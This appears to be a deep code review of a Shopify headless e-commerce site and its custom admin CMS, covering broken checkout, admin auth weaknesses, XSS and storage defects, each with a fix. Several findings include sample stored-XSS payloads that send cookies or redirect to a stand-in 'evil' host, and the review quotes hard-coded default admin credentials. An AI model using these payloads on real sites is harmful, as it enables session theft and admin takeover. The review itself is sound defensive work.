---
phase: FULL-CODE-REVIEW
reviewed: 2026-06-09T00:00:00Z
depth: deep
files_reviewed: 40+
status: issues_found
findings:
  critical: 11
  warning: 14
  info: 9
  total: 34
---

# Aneira Shopify Headless — Full Code Review (2026-06-09)

**Reviewed:** 2026-06-09
**Depth:** deep
**Scope:** Full `lib/`, `actions/`, `components/`, `app/`, `middleware.ts`, `next.config.mjs`, `supabase/migrations/`, plus the new custom CMS surface (`lib/cms/*`, `app/admin/*`, `actions/admin.ts`, all `components/admin/*`).

---

## Executive Summary

The Shopify headless plumbing (Storefront client, Customer Account OAuth2+PKCE, webhooks, wishlist) is in good shape after the Phase-2 / Phase-6-7-8 fix cycles — id-token nonce binding, single-flight refresh, RP-initiated logout `client_id`, and the `/account/*` layout-level gate are all landed. **The site is not ready for production, however**, for three independent reasons:

1. **Cart → Shopify checkout is dead end-to-end.** `resolveVariantId` only produces synthetic `stub:` GIDs, so the Shopify cart sync always short-circuits, `checkoutUrl` stays permanently `null`, and the "Proceed to Checkout" / "Buy It Now" buttons never fire — even with real Shopify env wired. The plumbing exists; nothing connects it.
2. **The custom admin CMS is a single chained takeover risk + a production-incompatible storage layer.** Default credentials are hard-coded, the login page advertises them when unset, the JWT secret falls back to a known constant, there is no rate limit on login, no env enforcement of `ADMIN_PASSWORD`/`ADMIN_SESSION_SECRET`, and the JSON store + image uploads write to a serverless-ephemeral filesystem with no atomicity, no concurrency guard, and no allowlist on uploaded MIME / extension types (stored-XSS surface).
3. **The site is missing roughly half of what "full e-commerce" means.** No order history page (dead link from `/account`), no addresses page, no wishlist page (the actions and Supabase backend are fully built but no UI consumes them), no search, no filter/pagination beyond a single chip row, no inventory display, no GDPR/cookie consent, no analytics wired, no policy pages (privacy / T&C / returns / shipping), no sitemap.xml, no robots.txt, no 404/error/loading routes, no security headers in `next.config.mjs`.

113 unit tests pass and `tsc --noEmit` is clean — but neither testbed exercises the cart→checkout chain end-to-end, the admin actions, the CMS store concurrency, or the upload validation. The green build masks the gaps.

The previous reviewers' BLOCKERS (BL-01 forge gate, BL-02 nonce, BL-03 refresh race) **are all addressed correctly** — re-verified file by file. New BLOCKERS surfaced below are all post-Phase-8 work or the new CMS layer.

---

## Critical Issues

### CR-01: Cart → Shopify checkout never works because every variant ID is a synthetic `stub:` GID

**Files:**
- `aneira2/lib/products.ts:349-364` (`resolveVariantId`, `stubVariantId`, `isStubVariantId`)
- `aneira2/components/StoreProvider.tsx:65-74, 192-198` (`syncAddToCart`)
- `aneira2/components/PDPView.tsx:60-63, 256-265` (Buy It Now / Add to Cart)
- `aneira2/components/Drawers.tsx:108, 211-212` (cart + wishlist lines fed from `getProduct` static seed)

**Issue:** `resolveVariantId(productId, size)` only ever consults `getProduct(productId)` — which is a lookup against the **static seed** `PRODUCTS` array. For every Shopify-backed product (and every CMS product) the lookup returns `undefined`, so `stubVariantId(productId)` is returned, every line yields `stub:<handle>:<idx>`, `isStubVariantId(...)` returns `true`, and `syncAddToCart` returns `null` *without ever calling Shopify*. `checkoutUrl` therefore stays permanently `null` and the "Proceed to Checkout" / "Buy It Now" buttons never light up — **not even when real Shopify env is wired**. The comment at `StoreProvider.tsx:62-64` claiming the path "silently lights up" once env arrives is materially false. The `FEProduct.variants[]` and `FEProduct.defaultVariantId` carrying *real* `gid://shopify/ProductVariant/...` IDs are plumbed through `loadProductByHandle` → PDPView, and then discarded at the StoreProvider boundary.

A second, related correctness gap: `Drawers.tsx` cart and wishlist lines call `getProduct(line.id)` and render the static-seed image/name/price. CMS-created products and any Shopify product not in the static seed render as **blank/skipped lines** (the `if (!p) return null;` branch). This is the actual user-visible failure mode in dev today.

**Fix:** Stop synthesising stub variant IDs. The cart should consume `FEProduct.variants[]` (already populated by the adapter and the CMS-to-FE mapper). Refactor:

```ts
// CartLine should carry the variant GID, not the product handle:
export type CartLine = { variantId: string; productId: string; qty: number; size?: string };

// In PDPView buyNow / addToCart, look up the variant on the product:
const variant = product.variants.find(v => v.title === selectedSize) ?? product.variants[0];
addToCart(product.id, variant.id, qty, selectedSize);

// StoreProvider passes variant.id directly to syncAddToCart — no resolve step,
// and the GID is `gid://shopify/ProductVariant/...` for both Shopify and CMS-
// published products. CMS products with `cms:` ids fail the GID regex inside
// the action, which is the intended fast-fail.

// Drawers must read product metadata from the cart line itself (carry name/
// image/price on the line, populated at add-to-cart time from FEProduct) rather
// than re-querying the static seed.
```

Add an e2e test that asserts a full add-to-cart → checkoutUrl populated → redirect-on-buy-now flow.

---

### CR-02: Admin authentication is takeover-by-default in production

**Files:**
- `aneira2/lib/cms/auth.ts:13-32, 42-50` (default password + dev-secret JWT)
- `aneira2/actions/admin.ts:25-40` (`loginAction` has no rate limit)
- `aneira2/components/admin/LoginForm.tsx:48-54` (UI advertises the default password)
- `aneira2/lib/env.ts:5-49` (no `ADMIN_PASSWORD` / `ADMIN_SESSION_SECRET` declared — bypasses the t3-env contract entirely)
- `aneira2/middleware.ts:35-44` (`/admin/login` is always reachable; presence-only edge gate)

**Issue:** This is one chained vulnerability with five reinforcing parts:

1. `getAdminPassword()` falls back to the literal string `'aneira-admin'` when `ADMIN_PASSWORD` is unset.
2. `secretKey()` falls back to `'aneira-dev-admin-secret-change-me-please-32+'` for the JWT signing key when neither `ADMIN_SESSION_SECRET` nor `IRON_SESSION_PASSWORD` is set. An attacker who knows the source can mint a valid `aneira_admin` cookie offline and bypass even the password gate.
3. `ADMIN_PASSWORD` and `ADMIN_SESSION_SECRET` are **not declared in `lib/env.ts`** — `npm run build` will never fail to remind the operator they are missing. The entire admin auth path silently uses `DEV_PASSWORD` / `DEV_SECRET` in any environment that hasn't manually exported the two raw env vars.
4. The login page (`LoginForm.tsx:48-54`) renders a visible hint **publicly displaying the default password** to anyone who loads `/admin/login` while the env is unset — including a deployed-to-Vercel preview or a forgotten staging URL indexed by Bing.
5. `loginAction` has zero rate limit. Even with a strong password the route is brute-forceable at full HTTP throughput.

The middleware's `pathname === ADMIN_LOGIN` early-out means `/admin/login` is always reachable, no matter the request origin. The site exposes a password-authenticated full-CMS admin with default-credentials + leaked-hint + no brute-force protection on the open internet.

**Fix:**

1. In `lib/env.ts`, add to the server schema and make required (no defaults):
   ```ts
   ADMIN_PASSWORD_HASH: z.string().min(32),     // store a hash, not the cleartext
   ADMIN_SESSION_SECRET: z.string().min(32),
   ```
2. Switch from cleartext compare to a constant-time hash compare. Use `crypto.scrypt` (Node built-in, available in Node runtime) or `bcrypt`. **Remove** `DEV_PASSWORD` and `DEV_SECRET` constants outright — no fallback is acceptable.
3. Remove the `showHint={usingDefaultCredentials()}` UI in `LoginForm.tsx`. The `usingDefaultCredentials()` helper itself becomes unreachable once step 1 lands.
4. Add a rate limiter to `loginAction`:
   ```ts
   import { rateLimiter } from '@/lib/rate-limit';
   const adminLoginLimiter = rateLimiter({ windowMs: 15*60_000, max: 5, prefix: 'admin:login' });
   // ...inside loginAction:
   const ip = (await headers()).get('x-forwarded-for')?.split(',')[0]?.trim() ?? 'anonymous';
   const { allowed, retryAfterMs } = await adminLoginLimiter.check(ip);
   if (!allowed) return { ok: false, error: `Too many attempts. Try again in ${Math.ceil(retryAfterMs/1000)}s.` };
   ```
5. Optionally: decode the admin JWT at the edge (jose works in Edge runtime) so even cookie *presence* requires a valid seal. Today's edge gate is bypassable with `aneira_admin=anything`; the page-layout call to `verifyAdminToken` catches it correctly but defense-in-depth is cheap.

---

### CR-03: Image upload has no MIME / extension allowlist — stored XSS via `.svg` / `.html` upload

**Files:**
- `aneira2/actions/admin.ts:64-78` (`uploadImageAction`)
- `aneira2/lib/cms/store.ts:57-72` (`saveUpload`)
- `aneira2/components/admin/ImageUploader.tsx:65-73` (client `accept="image/*"` only)

**Issue:** Path traversal is correctly prevented — `saveUpload` strips the extension to `[a-z0-9]{0,5}` and sanitises the base. **But the upload pipeline has no server-side content-type or extension allowlist.** An authenticated admin (or anyone who reaches the chained takeover in CR-02) can upload:

- `payload.svg` containing `<svg onload="fetch('/api/auth/logout');location='//evil'">` → stored at `/public/uploads/...-payload.svg` → served as `Content-Type: image/svg+xml` same-origin → **stored XSS** that fires whenever any user hits a page rendering the image (homepage hero, product card, journal, testimonial avatar — every CMS image surface).
- `index.html` — extension survives sanitisation, served as HTML, full-origin script execution.
- A polyglot JPEG/HTML — depending on how it's referenced (most Aneira surfaces use `<img>` / CSS `background-image`, so this is lower risk than the SVG vector).

The 8 MB cap is fine; it's the type validation that's missing. The client `accept="image/*"` attribute is advisory only — server actions take raw `FormData`, and a curl POST bypasses it.

**Fix:**

```ts
// In uploadImageAction (actions/admin.ts):
const ALLOWED = new Set(['image/jpeg', 'image/png', 'image/webp', 'image/gif']);
if (!ALLOWED.has(file.type)) return { error: 'Only JPEG, PNG, WebP, or GIF.' };

// In saveUpload (lib/cms/store.ts): pin extension by MIME, not by user filename.
const EXT_BY_MIME: Record<string, string> = {
  'image/jpeg': 'jpg', 'image/png': 'png', 'image/webp': 'webp', 'image/gif': 'gif',
};
const ext = EXT_BY_MIME[file.type] ?? 'jpg';

// Optionally verify the magic bytes (first 4 bytes) match the claimed MIME —
// otherwise a renamed .svg masquerading as image/jpeg passes the type check.
```

Reject SVG explicitly. If you need SVG support later, parse and `sanitize-html` it first (the dep is already in `package.json` and unused — see WR-13).

---

### CR-04: CMS JSON store is non-functional on serverless hosts + concurrent-write lossy + crash-corruptible

**Files:**
- `aneira2/lib/cms/store.ts:17-50` (`DATA_DIR`, `readCms`, `writeCms`, `updateCms`)
- `aneira2/lib/cms/store.ts:19, 57-72` (`UPLOADS_DIR` + `saveUpload`)
- `aneira2/lib/catalog-adapter.ts:76-83` (`cmsProducts` swallows read errors)

**Issue:** Four overlapping defects on the same surface:

1. **Production-incompatible:** `.data/cms.json` and `public/uploads/*` are written to the local filesystem at runtime. On Vercel / any serverless host the function filesystem is ephemeral and (for `/public/`) read-only at runtime — `fs.writeFile(path.join(process.cwd(), 'public', 'uploads', ...))` will either fail outright or persist only until the next cold start. Admin product edits and image uploads silently vanish. The `.gitignore` includes both paths so the data layer is also unrecoverable if you treat git as a backup. The header comment in `store.ts` acknowledges this in passing — but no fallback path is wired and nothing in env or runtime gates the local-only behavior.
2. **No write atomicity:** `fs.writeFile` is not atomic — a process kill (Vercel cold-shutdown, OOM, SIGKILL) mid-write produces a half-written `cms.json`. The next read calls `JSON.parse` on the truncated bytes, `readCms` catches the throw, and returns `EMPTY_CMS`. **Every customer-facing CMS surface (hero, journals, testimonials, collections, trust strip, metal prices, all admin products) instantly reverts to defaults — silent total data loss.**
3. **Read-modify-write race:** `updateCms` is `current = readCms(); next = mutate(current); writeCms(next)`. Two concurrent admin saves (the admin and an integration script, two admins, the admin and a webhook handler that wants to write CMS data later) will lose one of the two writes. No file lock, no Compare-And-Swap. Node single-threadedness doesn't save you across async boundaries.
4. **`readCms` swallows the parse error:** Same line as defect 2 — but worth calling out: the `catch { return EMPTY_CMS }` hides the corruption signal. There is no telemetry, no admin warning banner, no "we couldn't read your data" surface. The admin re-opens the dashboard and sees an empty store; they'll re-create the data, race the recovery against another deploy, and re-lose it.

**Fix:** This is the headline of the CMS surface and the right scope is to move the persistence layer out of the filesystem before any production traffic:

1. Move CMS reads/writes to Supabase. The Supabase client is already wired (`lib/supabase.ts`) with the service role key for server-only access; the schema for `cms_documents` is trivial (`key text primary key, data jsonb, updated_at timestamptz`). Apply optimistic concurrency with a row-level version column.
2. Move image uploads to Shopify Files (Admin API) or Supabase Storage / Cloudinary / S3 — anywhere that's actually persistent and CDN-served. Strip the `/public/uploads/` write path entirely.
3. Until the above lands, *do not* deploy the admin to production. Surface the limitation in the admin UI with a visible "DEV-ONLY" banner.
4. For local dev, write to `<DATA_DIR>/cms.json.tmp` then `fs.rename` for atomicity. Add a simple `fcntl`-style lock (`proper-lockfile`) around `updateCms` for the dev case.
5. In `readCms`, when `JSON.parse` throws, log error + telemetry rather than silently returning `EMPTY_CMS`. Ideally read from a `.bak` copy first.

---

### CR-05: JSON-LD injection (XSS) on PDP via product name / description

**Files:** `aneira2/app/product/[id]/page.tsx:82-89`

**Issue:** The product page emits two `<script type="application/ld+json">` tags via `dangerouslySetInnerHTML={{ __html: JSON.stringify(...) }}`. `JSON.stringify` does **not** escape `<`, so a product `name` or `description` containing the literal `</script>` (which can come from: a Shopify merchant typing it into the Admin, an admin user via the custom CMS `description` field, or — in the static-fallback path — a seed product if anyone ever pastes user-supplied data into the seed) terminates the `<script>` block early and any HTML that follows runs as page markup. A description of:

```
Beautiful ring.</script><script>fetch('https://evil/'+document.cookie)</script>
```

becomes executable script on every product page render.

**Fix:** Escape `<` (and conventionally also `>` and `&`) in the serialised JSON-LD:

```ts
const safeJsonLd = (obj: unknown) =>
  JSON.stringify(obj)
    .replace(/</g, '\\u003c')
    .replace(/>/g, '\\u003e')
    .replace(/&/g, '\\u0026');

<script
  type="application/ld+json"
  dangerouslySetInnerHTML={{ __html: safeJsonLd(productJsonLd(product)) }}
/>
```

Same fix for `breadcrumbJsonLd`. Industry standard — Next.js docs recommend the same escape pattern for inline-script payloads.

---

### CR-06: Hero `titleLines` and Collection `titleHtml` are injected via `dangerouslySetInnerHTML` with **zero sanitisation**

**Files:**
- `aneira2/app/page.tsx:70-77` (hero word-by-word HTML injection)
- `aneira2/app/page.tsx:125-128` (`c.titleHtml` collection card)
- `aneira2/components/admin/HeroEditor.tsx:46-51` + `aneira2/components/admin/CollectionsEditor.tsx:46-49` (admin UIs explicitly invite `<em>...</em>`)
- `package.json:35` (`sanitize-html` is a declared dependency that **nothing in the repo imports** — verified by grep)

**Issue:** The custom CMS's hero editor and collections editor expose raw-HTML input fields ("Wrap a word in `<em>...</em>` to italicise it in gold"). The home page renders these via `dangerouslySetInnerHTML` directly. An admin (or anyone with CR-02 takeover) can type:

```html
<em>quiet</em><img src=x onerror="fetch('//evil')">
```

into the hero title or a collection card's `titleHtml` and execute arbitrary script on the homepage for every visitor. The `sanitize-html` package is sitting unused in `package.json` — it should be applied at the editor save boundary, not at render time.

**Fix:**

1. Sanitise on **write**, not on read (so a future cache-bypass doesn't render unsanitised content): in `saveHeroAction` and `saveCollectionsAction`, pipe each user-controlled HTML field through `sanitize-html` with a tiny allowlist:
   ```ts
   import sanitizeHtml from 'sanitize-html';
   const ALLOW = { allowedTags: ['em', 'br'], allowedAttributes: {} };
   // hero.titleLines = hero.titleLines.map(l => sanitizeHtml(l, ALLOW));
   // collections[i].titleHtml = sanitizeHtml(collections[i].titleHtml, ALLOW);
   ```
2. The hero loop in `app/page.tsx:70-77` actually splits each line on whitespace and renders each word via `dangerouslySetInnerHTML` — which means an admin who wraps text in `<em>` for italicisation across word boundaries gets a broken render (the `<` ends up on one word, the `>` on the next). The current approach is both unsafe *and* incorrect. Render each `titleLine` as one `dangerouslySetInnerHTML` block (with sanitisation) instead of word-by-word.

---

### CR-07: Admin actions accept arbitrary input — no Zod validation on any save path

**Files:** `aneira2/actions/admin.ts:92-182` (every `save*Action`)

**Issue:** None of the admin server actions (`saveProductAction`, `saveHeroAction`, `saveJournalsAction`, `saveTestimonialsAction`, `saveCollectionsAction`, `saveTrustAction`, `saveMetalPricesAction`) validate their input with Zod. They accept the raw typed objects directly from the client. TypeScript types are erased at runtime; nothing prevents:

- `saveProductAction({ name: '<script>...</script>', collectionKey: 'arbitrary', price: 'NaN' as any, ... })` — `input.name.trim()` throws if name isn't a string; `collectionKey` is written verbatim to the store with no enum check; `Number(input.price) || 0` swallows bad input but the next save with a string-typed price could break the schema downstream.
- `saveHeroAction({ titleLines: ['a', null, 0, {}] as any })` — passes through, gets serialised into JSON, hero render-time crashes.
- `saveJournalsAction([{ id: '../../../etc/passwd' as any, ... }])` — `id` is written into JSX keys and (worse) into image-uploader `prefix` strings.

Compare to `actions/shopify-cart.ts` and `actions/shopify-wishlist.ts` which both correctly use `next-safe-action` + Zod. The admin actions skipped the framework entirely.

**Fix:** Wrap every admin action through `next-safe-action` with a Zod schema mirroring the corresponding `CmsX` type. Reuse `actionClient` from `lib/safe-action.ts`. While here, factor `requireAdmin()` into an action middleware (`actionClient.use(...)`) so the auth gate cannot be forgotten on a new action.

---

### CR-08: PDP "Buy It Now" can race the cart sync and redirect to a stale `checkoutUrl`

**Files:** `aneira2/components/PDPView.tsx:60-63` (`buyNow`)

**Issue:**
```ts
const buyNow = () => {
  addToCart(product.id, qty, selectedSize);
  if (checkoutUrl) window.location.href = checkoutUrl;
};
```

`addToCart` triggers `syncAddToCart` *asynchronously* (fire-and-forget — see StoreProvider:193-196). The redirect happens synchronously on the next line, **before** the new line is added to the Shopify cart. The user is sent to a `checkoutUrl` that reflects the **pre-this-click** cart state — i.e., to the previous Shopify cart, which doesn't contain the item they just clicked Buy It Now on. With an empty cart prior to the click, `checkoutUrl` is `null` and the click silently does nothing (no toast, no feedback — see `Drawers.tsx:8-14` for the only error path, which is wired to the in-drawer checkout button, not to Buy It Now).

Also: this is dead code today because of CR-01 (cart never syncs), but it becomes a real bug the moment CR-01 is fixed.

**Fix:** `addToCart` should return a promise that resolves with the updated cart's `checkoutUrl`:
```ts
const buyNow = async () => {
  const next = await addToCart(product.id, variant.id, qty, selectedSize);
  if (next?.checkoutUrl) window.location.href = next.checkoutUrl;
  else showToast('Could not start checkout. Please try again.');
};
```

Requires the StoreProvider refactor for CR-01 anyway.

---

### CR-09: `revalidatePublic` runs `revalidatePath('/shop/[filter]', 'page')` with a literal route-spec — not a real path

**Files:** `aneira2/actions/admin.ts:55-60`

**Issue:** `revalidatePath('/shop/[filter]', 'page')` — the second argument should be `'page'` for a specific route or `'layout'` for everything under it; the first should be a *literal* URL path (`/shop/everyday-gold`) or a route-group **with the type set to** `'page'`. Mixed syntax in Next 14.x is silently ignored on a slug literal like `'[filter]'` unless the dev server has the exact filesystem path. In practice this works in dev (Next resolves the literal segment in the file tree) but is fragile across versions and against any future refactor of the route group. Similarly `'/product/[id]'`.

The intent is to invalidate every product and collection page — that requires *tag-based* revalidation, not path-based. Better: tag every product page with a `product-${id}` tag at render time and call `revalidateTag('product-*')` (well, every known id) on save, or just revalidate `/` + the visible collection pages and let the rest fall through to ISR.

**Fix:**
```ts
function revalidatePublic() {
  revalidatePath('/', 'layout');         // catches /, /shop, /product/* via layout cache
  revalidatePath('/shop');
  // Per-product: caller knows the id, prefer revalidateTag.
}
// And in saveProductAction:
revalidateTag(`product-${id}`);
```

Combine with adding the tag to the product `fetch` in `lib/shopify/catalog.ts`. Until then, edits to an admin product won't reliably show up on the product page after save.

---

### CR-10: No security headers in `next.config.mjs` — no CSP, no X-Frame-Options, no X-Content-Type-Options, no Referrer-Policy

**Files:** `aneira2/next.config.mjs`

**Issue:** The Next config defines image domains (Unsplash + Shopify CDN — correct) but does not set any `headers()` block. Production therefore ships with:

- **No CSP** — combined with CR-05 and CR-06, this means the JSON-LD and CMS-HTML XSS vectors execute against the same origin with full access to cookies, including `aneira_session` and `aneira_admin`. A CSP with `script-src 'self' 'nonce-...'` would have contained both.
- **No `X-Frame-Options: DENY`** or `frame-ancestors 'none'` — admin pages can be iframed, supporting clickjacking against `loginAction` and the `delete product` button.
- **No `X-Content-Type-Options: nosniff`** — supports CR-03's stored-XSS path by letting browsers MIME-sniff a `.png` upload that's actually HTML.
- **No `Referrer-Policy`** — leaks `returnTo` query strings (which can include `/account/orders/12345`) to external CDNs (the Unsplash images fetched on every page).
- **No `Strict-Transport-Security`** — relies entirely on Vercel-side default, which is typically present but not guaranteed for custom domains.

**Fix:** Add a baseline `headers()` block:

```js
async headers() {
  return [{
    source: '/(.*)',
    headers: [
      { key: 'X-Frame-Options', value: 'DENY' },
      { key: 'X-Content-Type-Options', value: 'nosniff' },
      { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
      { key: 'Strict-Transport-Security', value: 'max-age=63072000; includeSubDomains; preload' },
      { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=()' },
      // CSP — start in report-only, then enforce. Will need a nonce middleware
      // for inline scripts (JSON-LD currently uses inline blocks).
      // { key: 'Content-Security-Policy', value: "default-src 'self'; img-src 'self' https://images.unsplash.com https://cdn.shopify.com data:; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self' https://*.myshopify.com https://shopify.com; frame-ancestors 'none'" },
    ],
  }];
}
```

Author CSP after CR-05 fix lands (so inline JSON-LD becomes nonce'd or moved server-side).

---

### CR-11: Admin shell logout `<button onClick={() => logoutAction()}>` exposes a Server-Action POST to CSRF via `<form>` from any origin? — confirm and harden

**Files:**
- `aneira2/components/admin/AdminShell.tsx:41-43`
- `aneira2/actions/admin.ts:42-45` (`logoutAction`)

**Issue:** Next.js Server Actions are POSTs to the page URL with a CSRF token in the request body; Next's runtime validates the origin/host against `experimental.serverActions.allowedOrigins`. **By default (no `experimental.serverActions` block in `next.config.mjs`), Next 14 accepts Server Actions from the *configured* domain only**, so CSRF from arbitrary external origins is blocked.

**However:** the admin actions are far higher value than a typical Server Action surface. The configuration is implicit and easy to break (the moment someone adds an `experimental.serverActions = { allowedOrigins: ['*'] }` for some webhook integration, or deploys to a preview URL that ends up shared, the entire admin CMS is CSRF-able). This is hardening, not an active exploit.

Also: `logoutAction` accepts both GET (via the link click) and POST — Server Actions are POST-only but the `<button onClick={() => logoutAction()}>` pattern invokes it from the client. Better to express as a `<form action={logoutAction}>` so the POST is explicit and a CSP `form-action 'self'` can lock it down.

The `/api/auth/logout` route handler is correctly POST-or-GET and tightly scoped.

**Fix:**

1. Explicitly configure `next.config.mjs`:
   ```js
   experimental: {
     serverActions: {
       allowedOrigins: ['aneira.co', 'www.aneira.co'],   // and your preview domain
       allowedForwardedHosts: ['aneira.co', 'www.aneira.co'],
     },
   },
   ```
2. Refactor mutating admin actions to forms with explicit `action={...}` props rather than `onClick` handlers — surfaces the CSRF-relevant code site to reviewers.
3. Add the `Content-Security-Policy: form-action 'self'` directive when CSP lands.

---

## Warnings

### WR-01: PDP doesn't display variant availability — sold-out / pre-order products go silently into the cart

**Files:**
- `aneira2/components/PDPView.tsx` (no usage of `availableForSale` anywhere)
- `aneira2/lib/catalog-types.ts` / `lib/shopify/adapter.ts` (`FEVariant.available` is populated)

**Issue:** The catalog adapter maps `variant.availableForSale` → `FEVariant.available` correctly. PDPView never reads it. The size selector and "Add to Cart" / "Buy It Now" buttons are enabled for sold-out variants. Customers can add an out-of-stock piece, the Shopify cart `userErrors[]` will reject the add (handled correctly in `lib/shopify/cart.ts:106-115`), and the action throws a `ConflictError` — but the UI has no display to prevent the click in the first place. JSON-LD also unconditionally claims `availability: 'InStock'` regardless of reality.

**Fix:**
1. Disable size buttons for variants where `available === false`; show "Sold out" badge.
2. Disable Add to Cart / Buy It Now and replace with "Notify me" or "Email when restocked" for sold-out default variants.
3. JSON-LD: `availability: defaultVariant.available ? 'https://schema.org/InStock' : 'https://schema.org/OutOfStock'`.

### WR-02: Shop page sort `'newest'` and `'featured'` are no-ops

**Files:** `aneira2/components/ShopView.tsx:22-27`

**Issue:**
```ts
const sorted = useMemo(() => {
  const base = [...products];
  if (sort === 'price-asc') base.sort((x, y) => x.price - y.price);
  else if (sort === 'price-desc') base.sort((x, y) => y.price - x.price);
  return base;
}, [products, sort]);
```

`'featured'` is the no-sort fallback (intentional). `'newest'` is offered in the dropdown but the switch has no case — it silently degrades to insertion order. There's no `createdAt` on `FEProduct` to sort by anyway. Dead/misleading option.

**Fix:** Drop the option, or thread `createdAt` from Shopify / CMS through to `FEProduct` and implement the sort.

### WR-03: `actions/shopify-cart.ts` defines a local `GID_RE` instead of using the single-source `gid.ts`

**Files:** `aneira2/actions/shopify-cart.ts:35-39`, `aneira2/lib/shopify/gid.ts`

**Issue:** `gid.ts` exists specifically to be the single source of truth (`ANY_GID_RE`, `PRODUCT_VARIANT_GID_RE`, `CART_LINE_GID_RE`) and `actions/shopify-wishlist.ts` correctly uses `PRODUCT_VARIANT_GID_RE`. Cart actions re-declare `GID_RE = /^gid:\/\/shopify\/[A-Za-z]+\/[A-Za-z0-9_-]+$/` — which is `ANY_GID_RE` exactly — and reuse it for both `merchandiseIdSchema` (should be `PRODUCT_VARIANT_GID_RE`) and `lineIdSchema` (should be `CART_LINE_GID_RE`). Cart actions therefore accept e.g. a `gid://shopify/Order/...` as a `merchandiseId`; downstream Shopify rejects, but the validation is looser than designed.

**Fix:** Import from `@/lib/shopify/gid` and tighten:
```ts
import { PRODUCT_VARIANT_GID_RE, CART_LINE_GID_RE } from '@/lib/shopify/gid';
const merchandiseIdSchema = z.string().regex(PRODUCT_VARIANT_GID_RE, 'Invalid ProductVariant GID');
const lineIdSchema = z.string().regex(CART_LINE_GID_RE, 'Invalid CartLine GID');
```

### WR-04: `removeFromCart` writes a local-line-key (handle:size) to the Shopify remove action — type mismatch will reject every call

**Files:** `aneira2/components/StoreProvider.tsx:209-215`

**Issue:**
```ts
const removeFromCart = useCallback((key: string) => {
  setCart((prev) => prev.filter((l) => lineKey(l) !== key));
  void syncRemoveFromCart(key);   // <-- key is "slim-rope-chain:18\"" but action expects gid://shopify/CartLine/...
}, []);
```

`syncRemoveFromCart` calls `removeFromCartAction({ lineIds: [lineId] })` which validates against `lineIdSchema` (CartLine GID regex). The local cart key never matches — every call fails the Zod validation and the `try/catch` swallows it silently. The local cart drops the line correctly; the Shopify cart still contains it (or would, if CR-01 ever let lines through). This is the same shape as CR-01: the local store and the server store have diverged conceptions of identity.

**Fix:** Part of the CR-01 refactor. Each local cart line must carry the Shopify CartLine GID returned by `cartLinesAdd` so removes/updates target the right line.

### WR-05: `lib/cms/store.ts` saves uploads under a server-mutable `public/uploads/` — a stale image URL keeps pointing to the file even after admin "removes" it

**Files:**
- `aneira2/lib/cms/store.ts:57-72` (`saveUpload`)
- `aneira2/components/admin/ImageUploader.tsx:45` (`removeAt`)
- `aneira2/actions/admin.ts:128-135` (`deleteProductAction`)

**Issue:** Removing an image from a product or deleting the product wipes the reference but **never deletes the file from disk**. Over time this becomes a growing pile of orphaned assets that:

- continue to be public-readable at their old URLs (anyone with the URL bookmarked or in browser history retains access — privacy + brand-control issue if the merchant ever takes down an SKU that was published prematurely)
- consume disk / build-artifact space on every redeploy (Vercel deploys `public/` as static assets; the bundle bloats by every uploaded image ever)

**Fix:** When CR-04 is addressed by moving to Supabase Storage / S3 / Shopify Files, add a `DELETE` on every image-removed and product-deleted path. Add a periodic GC sweep that finds files in `uploads/` not referenced by any CMS document.

### WR-06: `loadProductByHandle` returns the CMS hit **without consulting Shopify for variant availability or live pricing**

**Files:** `aneira2/lib/catalog-adapter.ts:174-197`

**Issue:** A CMS-created product short-circuits the Shopify fetch (`return cmsHit;`). Once a product is also published to Shopify and carries the same handle, the merchant will edit price/inventory in Shopify Admin — the CMS hit keeps masking those edits and the public PDP shows stale CMS data forever (or until the admin deletes the CMS entry). The comment in `lib/cms/to-fe.ts:7-9` acknowledges this is intentional ("Once published to Shopify, the real catalog entry … takes over"), but the takeover doesn't happen automatically — it requires the merchant to remember to delete the CMS entry. Easy to forget; high blast radius.

**Fix:** Either (a) auto-prefer Shopify when both exist (only show CMS for handles where Shopify returns null), or (b) add a `cmsOverride: boolean` flag on the CMS product so the merchant explicitly opts to mask Shopify. Either way: surface the duality in the admin UI ("This product also exists in Shopify — your CMS values will hide the Shopify version. [Use Shopify instead]").

### WR-07: Image-uploader concurrent uploads silently lose error info

**Files:** `aneira2/components/admin/ImageUploader.tsx:26-43`

**Issue:** The for-loop uploads files sequentially; if any one upload returns an error, the loop continues and only the *last* error is shown. The user uploads a 12 MB file alongside three valid ones, sees "Image must be under 8 MB" but their three valid uploads also happened. They press save, the cover-image picker is suddenly four images, they assumed it was three — UX confusion.

**Fix:** Aggregate errors, or fail-fast on the first error. Show per-file status.

### WR-08: `MetalPriceBar` is rendered at the layout level and forces every page to be dynamic

**Files:** `aneira2/app/layout.tsx:25-46`, `aneira2/lib/cms/public.ts:165-167` (`getMetalPrices`)

**Issue:** `await getMetalPrices()` reads the CMS JSON file on **every** request to **every** page. The root layout therefore can never be static — every navigation forces a server roundtrip through `fs.readFile`. With CR-04's filesystem caveats, this is also a cold-start latency hit.

**Fix:** Either cache the result for 60 s with `unstable_cache`, or move metal-prices to the client and hydrate via a tiny API route. Once CR-04 is addressed (move to Supabase), this becomes a free DB hit cacheable at the edge.

### WR-09: `app/page.tsx` `dangerouslySetInnerHTML={{ __html: word + ' ' }}` per-word is broken for `<em>` spanning multiple words

**Files:** `aneira2/app/page.tsx:67-78`

**Issue:** As noted in CR-06: the line is split on whitespace and each *word* is rendered via `dangerouslySetInnerHTML`. The default hero text "language of luxury." with no `<em>` works fine, but a custom hero of "A <em>quiet</em> language of luxury." — the documented example in the admin UI — splits to `['A', '<em>quiet</em>', 'language', 'of', 'luxury.']`. The "A " and `<em>quiet</em>` render as separate `<span class="word">` blocks with trailing spaces, fine. But "A <em>quiet language</em> of luxury." splits to `['A', '<em>quiet', 'language</em>', 'of', 'luxury.']` — two `<span>`s render unbalanced HTML, browser auto-closes/wraps, the result is rendered but the styling is broken.

**Fix:** Per-line `dangerouslySetInnerHTML` (after sanitization per CR-06) instead of per-word.

### WR-10: `actions/shopify-cart.ts` `updateBuyerIdentityAction` accepts a `customerAccessToken` from client input — never validated against the actual session

**Files:** `aneira2/actions/shopify-cart.ts:60-65, 155-164`

**Issue:**
```ts
const buyerIdentitySchema = z.object({
  ...
  customerAccessToken: z.string().min(1).optional(),
});
```

A client can pass *any* string as `customerAccessToken`; the action forwards it verbatim to `cartBuyerIdentityUpdate`. Shopify will reject malformed tokens, but the input boundary should never accept a Customer Account API token from untrusted input in the first place. The correct flow is to read the access token server-side from the iron-session.

